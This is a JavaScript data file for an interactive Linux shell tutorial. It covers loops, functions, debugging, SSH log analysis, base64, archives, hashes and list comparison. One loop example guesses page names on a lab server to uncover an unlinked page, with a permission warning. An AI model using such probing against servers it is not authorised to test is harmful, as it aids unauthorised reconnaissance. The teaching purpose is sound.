        code: `for f in *.log; do echo "$f starts: $(head -n 1 $f | cut -c1-15)"; done`,
        cwd: '~/logs',
        out: `auth.log starts: Mar 15 00:17:01
auth2.log starts: Apr 18 00:17:01`,
      },
      {
        title: 'Try a list of page names',
        script: 'findpages.sh',
        code: `bash findpages.sh`,
        cwd: '~/scripts',
        out: `404 admin.html
404 login.html
200 index.html
404 secret.html
404 backup.html
404 staff.html
200 staff-old.html
404 test.html`,
        note: 'The server from section 26 answers 200 for a page that exists and 404 for one that doesn’t. `pages.txt` holds the guesses.',
      },
      {
        title: 'Show only the pages that exist',
        code: `bash findpages.sh | grep '^200'`,
        cwd: '~/scripts',
        out: `200 index.html
200 staff-old.html`,
        note: 'Nothing links to staff-old.html, but a guess finds it. Only do this to servers you have permission to test.',
      },
    ],
    traps: [
      'A `while` loop that never changes its own test runs forever. Press Ctrl + C.',
      'Every `do` needs a `done`.',
      '`for w in $(cat file)` splits on spaces too. For whole lines use `while read -r line`.',
      'Test a loop with `echo` in front of the command first, above all when the command is `rm`.',
    ],
  },

  // ---------------------------------------------------------------- 32
  {
    id: 'functions',
    num: '32',
    label: 'Functions',
    group: 'scripting',
    icon: 'M4 5h16v5H4zM12 10v4M6 14h12v5H6z',
    title: 'Reusing code with functions',
    lead: 'A function is a named block of commands. Defining it runs nothing; typing its name runs the block.',
    ref: [
      ['greet() { … }', 'Define: nothing runs yet'],
      ['greet', 'Call: no parentheses'],
      ['greet Alice', 'Call with an argument'],
      ['$1 inside a function', 'The function’s first argument, not the script’s'],
      ['greet "$1"', 'Pass the script’s first argument on'],
      ["grep -n 'greet' script.sh", 'Find where it is defined and called'],
    ],
    examples: [
      {
        title: 'Define once, call twice',
        script: 'greet.sh',
        code: `bash greet.sh`,
        cwd: '~/scripts',
        out: `Hello, Alice!
Hello, Bob!`,
      },
      {
        title: 'Define before you call',
        script: 'early.sh',
        code: `bash early.sh`,
        cwd: '~/scripts',
        out: `early.sh: line 2: greet: command not found
Hello`,
        note: 'On line 2 bash hasn’t read the definition yet. The same call works on line 6.',
      },
      {
        title: 'Build a message from several calls',
        script: 'pieces.sh',
        code: `bash pieces.sh`,
        cwd: '~/scripts',
        out: `----------------
Host: 10.0.4.15
Port: 22
State: open
----------------`,
        note: 'The order of the calls decides the output, not the order of the definitions.',
      },
      {
        title: 'A function has its own $1',
        script: 'scope.sh',
        code: `bash scope.sh nmap`,
        cwd: '~/scripts',
        out: `In the script, $1 is: nmap
Inside the function, $1 is: scan complete
Inside the function, $1 is: 
Inside the function, $1 is: nmap
Back in the script, $1 is: nmap`,
        note: 'Called with nothing, the function’s `$1` is empty, even though the script’s `$1` is set.',
      },
      {
        title: 'Trace a value back to its call',
        code: `grep -n 'log_me' scanner.sh
bash scanner.sh nmap localhost quick
cat scan.log`,
        cwd: '~/scripts',
        out: `13:log_me() {
23:log_me "$mode scan of $target"
25:log_me "scan complete"
22/tcp open  ssh
80/tcp open  http
LOG: quick scan of localhost
LOG: scan complete`,
        note: 'The first match is the definition, the other two are the calls. The full script is in section 30.',
      },
      {
        title: 'A function in a loop',
        script: 'even.sh',
        code: `bash even.sh`,
        cwd: '~/scripts',
        out: `4 is even
7 is odd
10 is even`,
        note: '`%` gives the remainder of a division. Even numbers leave 0.',
      },
    ],
    traps: [
      'A function that is never called does nothing, and bash won’t mention it.',
      'Wrong output, no error? Check the order of the calls before you change the functions.',
      'In `greet() { echo hi; }` on one line, the space after `{` and the last `;` are required.',
    ],
  },

  // ---------------------------------------------------------------- 33
  {
    id: 'debugging',
    num: '33',
    label: 'Fixing broken scripts',
    group: 'scripting',
    icon: 'M8 9a4 4 0 0 1 8 0v6a4 4 0 0 1-8 0zM3 8l5 3M21 8l-5 3M3 18l5-3M21 18l-5-3M9 5 7 3M15 5l2-2',
    title: 'Fixing broken scripts',
    lead: 'Read the first error, fix that one thing, run it again. One mistake can cause several messages, so the rest may disappear on their own.',
    ref: [
      ['script.sh: line 4: …', 'Where bash gave up. The mistake may be earlier'],
      ['unexpected end of file', 'A `fi`, `done` or `esac` is missing'],
      ['unexpected EOF while looking for matching `"\'', 'A quote was never closed'],
      ['[5: command not found', 'No space after `[`'],
      ['name: command not found', 'Spaces around `=`, or a typo'],
      ['bash -n script.sh', 'Check the syntax without running anything'],
      ['bash -x script.sh', 'Show each command as it runs'],
      ['set -x  /  set +x', 'Turn that on / off inside a script'],
      ['set -e', 'Stop the script at the first command that fails'],
    ],
    examples: [
      {
        title: 'A missing fi',
        script: 'nofi.sh',
        code: `bash nofi.sh`,
        cwd: '~/scripts',
        out: `nofi.sh: line 6: syntax error: unexpected end of file`,
        note: 'Bash reached the end still waiting for `fi`. The line it names isn’t where the `fi` belongs.',
      },
      {
        title: 'A quote that never closes',
        script: 'noquote.sh',
        code: `bash noquote.sh`,
        cwd: '~/scripts',
        out: `noquote.sh: line 2: unexpected EOF while looking for matching \`"'`,
        note: 'Everything after the open quote became text, so not even `whoami` ran.',
      },
      {
        title: 'A missing ;;',
        script: 'nosemi.sh',
        code: `bash nosemi.sh start`,
        cwd: '~/scripts',
        out: `nosemi.sh: line 4: syntax error near unexpected token \`)'
nosemi.sh: line 4: \`  stop)  echo "Stopping" ;;'`,
        note: 'The error points at line 4, but the `;;` is missing from line 3.',
      },
      {
        title: 'Three mistakes, one at a time',
        script: 'stacked.sh',
        code: `cp stacked.sh fixed.sh
bash fixed.sh
sed -i 's/name = /name=/' fixed.sh
bash fixed.sh
echo "fi" >> fixed.sh
bash fixed.sh
sed -i 's/if \\["/if [ "/' fixed.sh
bash fixed.sh`,
        cwd: '~/scripts',
        out: `fixed.sh: line 2: name: command not found
fixed.sh: line 5: syntax error: unexpected end of file
fixed.sh: line 5: syntax error: unexpected end of file
fixed.sh: line 3: [Alice: command not found
Welcome, Alice`,
        note: 'The third mistake, a missing space after `[`, only shows up once the first two are fixed. `sed -i` edits the file here; in practice you would open it in `nano`.',
      },
      {
        title: 'Check without running',
        code: `bash -n nofi.sh
bash -n hello.sh && echo "syntax OK"`,
        cwd: '~/scripts',
        out: `nofi.sh: line 6: syntax error: unexpected end of file
syntax OK`,
        note: 'This finds broken syntax only. A misspelled command or variable still passes.',
      },
      {
        title: 'Watch a script work',
        code: `bash -x countdown.sh`,
        cwd: '~/scripts',
        out: `+ count=3
+ '[' 3 -gt 0 ']'
+ echo 'Count: 3'
Count: 3
+ count=2
+ '[' 2 -gt 0 ']'
+ echo 'Count: 2'
Count: 2
+ count=1
+ '[' 1 -gt 0 ']'
+ echo 'Count: 1'
Count: 1
+ count=0
+ '[' 0 -gt 0 ']'
+ echo 'Done, count is now 0'
Done, count is now 0`,
        note: 'Lines with `+` are the commands, with every variable already filled in. The script is in section 31.',
      },
      {
        title: 'Stop at the first failure',
        script: 'order.sh',
        code: `bash -e order.sh; echo "status: $?"`,
        cwd: '~/scripts',
        out: `1. Starting
cat: missing.txt: No such file or directory
status: 1`,
        note: '`bash -e` does the same as `set -e` at the top of the script. Compare with section 28: “Still going” is gone and the status is `1`.',
      },
    ],
    traps: [
      'Fix the first error, not the last. Later ones are often side effects.',
      'For an end-of-file error, start at the reported line and read upwards.',
      '`set -e` ignores failures inside an `if` test, and in every part of a pipe except the last.',
    ],
  },

  // ---------------------------------------------------------------- 34
  {
    id: 'logscript',
    num: '34',
    label: 'A log analysis script',
    group: 'scripting',
    icon: 'M4 20V4M4 20h16M8 16v-4M12 16V7M16 16v-6',
    title: 'Building a log analysis script',
    lead: 'Test each question at the prompt, then put the answers in one script. The next folder of logs takes one command.',
    ref: [
      ['ls *.log | wc -l', 'How many logs are there?'],
      ['wc -l *.log', 'Lines in each, then a total'],
      ["grep 'text' *.log", 'Search them all; each match starts with its file name'],
      ["grep -h 'text' *.log", 'The same without the file names'],
      ["awk '{print $(NF-3)}'", 'Fourth field from the end: the IP on every login line'],
      ['sort | uniq -c | sort -nr | head -n 5', 'Top five'],
      ['sort | uniq -c | sort -n | tail -n 1', 'The top one'],
      ["uniq -c | awk '$1 > 10'", 'Only values seen more than 10 times'],
      ['sort -u', 'Each value once'],
    ],
    examples: [
      {
        title: 'How much is there to read?',
        code: `ls *.log | wc -l
wc -l *.log`,
        cwd: '~/logs',
        out: `2
  5415 auth.log
  1063 auth2.log
  6478 total`,
        note: 'Know the number of files first. A script that reads only one gives a wrong answer without an error.',
      },
      {
        title: 'Failed logins in every log',
        code: `grep -c 'Failed password' *.log
grep 'Failed password' *.log | wc -l`,
        cwd: '~/logs',
        out: `auth.log:3276
auth2.log:0
3276`,
        note: '`-c` counts per file. `wc -l` counts them all together.',
      },
      {
        title: 'Who attacked the most?',
        code: `grep -h 'Failed password' *.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr | head -n 5`,
        cwd: '~/logs',
        out: `   1100 175.126.176.21
    815 61.177.172.13
    517 218.92.0.112
    338 45.148.10.62
    236 103.99.0.122`,
        note: 'More than in section 20, which left out the “invalid user” lines. Counting from the end reads the IP on both kinds.',
      },
      {
        title: 'How many IPs failed more than 10 times?',
        code: `grep -h 'Failed password' *.log | awk '{print $(NF-3)}' | sort | uniq -c | awk '$1 > 10' | wc -l`,
        cwd: '~/logs',
        out: `10`,
        note: 'After `uniq -c`, `$1` is the count and `$2` the IP.',
      },
      {
        title: 'Logins or people?',
        code: `grep -h 'Accepted password' *.log | wc -l
grep -h 'Accepted password' *.log | awk '{print $(NF-3)}' | sort -u | wc -l`,
        cwd: '~/logs',
        out: `22
4`,
        note: 'The first number counts logins, the second the addresses they came from.',
      },
      {
        title: 'All of it in one script',
        script: 'log_report.sh',
        code: `bash log_report.sh ~/logs`,
        cwd: '~/scripts',
        out: `Log files:       2
Events:          6478
Failed logins:   3276
Accepted logins: 22
Top attacker (tries, IP):
   1100 175.126.176.21
IPs that got in, and how often they failed:
10.0.4.15 0
175.126.176.21 1100
192.168.86.23 0
192.168.86.40 0`,
        note: 'One address failed 1100 times and also got in. That is where an investigation starts.',
      },
    ],
    traps: [
      'Look at the filtered lines before you count them. A wrong pattern still gives a number.',
      'Without `-n`, `sort` puts 9 after 10, and the last line isn’t the largest count.',
      '`tail -n 1` hides a tie. Look at the top five once.',
      'If the IP column shows words or port numbers, the field number is wrong for that kind of line.',
    ],
  },

  // ---------------------------------------------------------------- 35
  {
    id: 'encoding',
    num: '35',
    label: 'Encoding, archives and hashes',
    group: 'verify',
    icon: 'M5 11h14v10H5zM8 11V7a4 4 0 0 1 8 0v4M12 15v2',
    title: 'Encoding, archives and hashes',
    lead: 'Base64 rewrites a file as plain text, zip packs files together, and a hash is a fingerprint of a file’s exact contents.',
    ref: [
      ['base64 file', 'Encode: letters, digits, `+`, `/`, often `=` at the end'],
      ['base64 -d file > new', 'Decode into a new file'],
      ['unzip file.zip', 'Extract here'],
      ['unzip -l file.zip', 'List the contents only'],
      ['unzip -P password file.zip', 'Extract with a password'],
      ['skipping: … incorrect password', 'That file is locked'],
      ['wc -c file', 'Size in bytes'],
      ['md5sum file', 'The file’s MD5 fingerprint: always 32 characters'],
      ['md5sum * | grep HASH', 'Which file has this fingerprint?'],
      ['sha256sum file', 'A stronger fingerprint, used the same way'],
    ],
    examples: [
      {
        title: 'Encode and decode',
        code: `echo "Meet at noon" | base64
echo "TWVldCBhdCBub29uCg==" | base64 -d
echo "***" | base64 -d`,
        out: `TWVldCBhdCBub29uCg==
Meet at noon
base64: invalid input`,
        note: 'No password was needed: base64 is not encryption. Text that isn’t base64 gives an error.',
      },
      {
        title: 'Decode a file',
        code: `base64 -d file01 > file01_decoded
wc -c file01 file01_decoded
head -n 3 file01_decoded`,
        cwd: '~/evidence/encoded',
        out: `296 file01
217 file01_decoded
513 total
Decoded file 01
record 1 of file 01
record 2 of file 01`,
        note: 'No message means it worked. The encoded copy is about a third larger.',
      },
      {
        title: 'Decode a folder, find one by size',
        code: `for f in file??; do base64 -d $f > \${f}_decoded; done
wc -c *_decoded | grep 4821
head -n 1 file07_decoded`,
        cwd: '~/evidence/encoded',
        out: `4821 file07_decoded
You found it: the only file that is 4821 bytes.`,
        note: '`file??` matches two characters after “file”, so files already decoded are left alone.',
      },
      {
        title: 'Extract a zip',
        code: `unzip archive1.zip
cat note1.txt`,
        cwd: '~/evidence/archives',
        out: `Archive:  archive1.zip
 extracting: note1.txt               
Note 1: nothing unusual here.`,
      },
      {
        title: 'Which archives are locked?',
        code: `for z in *.zip; do unzip -o -P wrong $z 2>&1 | grep skipping; done`,
        cwd: '~/evidence/archives',
        out: `   skipping: note3.txt               incorrect password
   skipping: note5.txt               incorrect password`,
        note: 'Giving a wrong password on purpose stops unzip from asking for one. Check the whole set: here two of the six are locked.',
      },
      {
        title: 'Open a locked archive',
        code: `unzip -P winter26 archive3.zip
cat note3.txt`,
        cwd: '~/evidence/archives',
        out: `Archive:  archive3.zip
 extracting: note3.txt               
Note 3: this one was locked.`,
        note: 'Leave out `-P` and unzip asks for the password, which keeps it out of your history.',
      },
      {
        title: 'Same size, different file',
        code: `wc -c report3.txt report4.txt
md5sum *.txt`,
        cwd: '~/evidence/reports',
        out: `32 report3.txt
32 report4.txt
64 total
8964aa673cee59d520fe55741d701fbc  report1.txt
8964aa673cee59d520fe55741d701fbc  report2.txt
8964aa673cee59d520fe55741d701fbc  report3.txt
05bf3bf8f566eafe9f781c29107f91c2  report4.txt
8964aa673cee59d520fe55741d701fbc  report5.txt
8964aa673cee59d520fe55741d701fbc  report6.txt`,
        note: 'One changed character gives a completely different hash. Compare the two files with `diff` (section 36).',
      },
      {
        title: 'Find a file by its hash',
        code: `hash=$(md5sum report4.txt | cut -d' ' -f1)
md5sum *.txt | grep $hash`,
        cwd: '~/evidence/reports',
        out: `05bf3bf8f566eafe9f781c29107f91c2  report4.txt`,
        note: 'Normally the hash is given to you: paste it after `grep`.',
      },
    ],
    traps: [
      'Base64 hides nothing. Anyone can decode it.',
      'Redirect decoded output to a file. Binary data on the screen can garble the terminal.',
      'Not every `skipping` means a wrong password. `unzip` can’t open AES-encrypted zips even with the right one; use `7z`.',
      'MD5 is fine for spotting a changed or damaged file, but two different files can be made to share one. Use `sha256sum` when someone might be cheating.',
    ],
  },

  // ---------------------------------------------------------------- 36
  {
    id: 'compare',
    num: '36',
    label: 'Comparing lists and epoch time',
    group: 'verify',
    icon: 'M4 4h6v16H4zM14 4h6v16h-6zM7 9h0M17 9h0',
    title: 'Comparing lists and epoch time',
    lead: 'Compare what is there with what should be there, and the extra line stands out. Many logs store time as a count of seconds, which `date` turns into a date.',
    ref: [
      ['diff a b', '`<` only in a, `>` only in b'],
      ['comm -23 a b', 'Only in a. Both files must be sorted'],
      ['comm -13  /  comm -12', 'Only in b / in both'],
      ['sort a -o a', 'Sort a file in place'],
      ['<(command)', 'Use a command’s output where a file is expected'],
      ['grep -Fxvf b a', 'Lines of a that aren’t in b. No sorting needed'],
      ['epoch time', 'Seconds since 1 January 1970, 00:00 UTC'],
      ['date -u -d @1700000000', 'Epoch to a readable date, in UTC'],
      ["date -u -d '2024-01-01' +%s", 'A date to epoch'],
      ["date -u -d @N '+%F %T'", 'Choose the format: 2023-11-14 22:13:20'],
    ],
    examples: [
      {
        title: 'Look at the two lists',
        code: `wc -l *_files.txt
head -n 3 system_files.txt`,
        cwd: '~/evidence/lists',
        out: ` 10 allowed_files.txt
 10 system_files.txt
 20 total
/usr/bin/ssh
/etc/passwd
/home/student/readme.txt`,
        note: 'One list holds what was found on a system, the other what is allowed. They have the same number of lines, so counting won’t find the odd one.',
      },
      {
        title: 'The unlisted file, with grep',
        code: `grep -Fxvf allowed_files.txt system_files.txt`,
        cwd: '~/evidence/lists',
        out: `/tmp/.cache/shadow_backup.zip`,
        note: '`-f` reads patterns from the file, `-F` takes them literally, `-x` matches whole lines, `-v` keeps what doesn’t match.',
      },
      {
        title: 'The same answer with comm',
        code: `comm -23 <(sort system_files.txt) <(sort allowed_files.txt)`,
        cwd: '~/evidence/lists',
        out: `/tmp/.cache/shadow_backup.zip`,
        note: '`-23` hides columns 2 (only in the second list) and 3 (in both).',
      },
      {
        title: 'Both directions with diff',
        code: `diff <(sort system_files.txt) <(sort allowed_files.txt)`,
        cwd: '~/evidence/lists',
        out: `5d4
< /tmp/.cache/shadow_backup.zip
9a9
> /usr/bin/wget`,
        note: '`<` is on the system but not allowed. `>` is allowed but not on the system.',
      },
      {
        title: 'Epoch to a date and back',
        code: `date -u -d @0
date -u -d @1700000000
date -u -d '2023-11-14 22:13:20' +%s`,
        out: `Thu Jan  1 00:00:00 UTC 1970
Tue Nov 14 22:13:20 UTC 2023
1700000000`,
        note: 'Keep the `-u`. Without it, two people in different time zones read two different times.',
      },
      {
        title: 'Seconds between two events',
        code: `echo $((1700003661 - 1700000000))
date -u -d @3661 +%T`,
        out: `3661
01:01:01`,
        note: 'Subtracting works because epoch time is only a number: 1 hour, 1 minute, 1 second.',
      },
      {
        title: 'Convert a whole list',
        code: `head -n 2 epochs.txt
while read -r t; do date -u -d @$t '+%F %T'; done < epochs.txt > dates.txt
head -n 2 dates.txt`,
        cwd: '~/evidence/lists',
        out: `1673563310
1676395545
2023-01-12 22:41:50
2023-02-14 17:25:45`,
      },
      {
        title: 'How many events in 2024?',
        code: `grep '^2024' dates.txt | head -n 2
grep '^2024' dates.txt | wc -l`,
        cwd: '~/evidence/lists',
        out: `2024-01-08 07:44:25
2024-01-12 15:10:57
24`,
        note: 'Look at the lines first, then count. The `^` keeps a 2024 elsewhere on the line from matching.',
      },
    ],
    traps: [
      '`comm` on unsorted files gives wrong answers. Sort both first.',
      'Compare in the right direction: swap the two files and you get what is missing instead of what is extra.',
      'A 13-digit timestamp is in milliseconds. Drop the last three digits before you convert it.',
      'Whether a file belongs depends on the allowed list. If that list is out of date, so is the answer.',
    ],
  },
];

export const SANDBOX = {
  id: 'sandbox',
  num: '▶',
  label: 'Sandbox',
  group: 'run',
  icon: 'M3 4h18v16H3zM7 9l3 3-3 3M12 15h5',
  title: 'Sandbox',
  lead: 'A real Alpine Linux 3.19 machine running in your browser, with the practice files and logs. Type here, or press Try it on any example.',
};
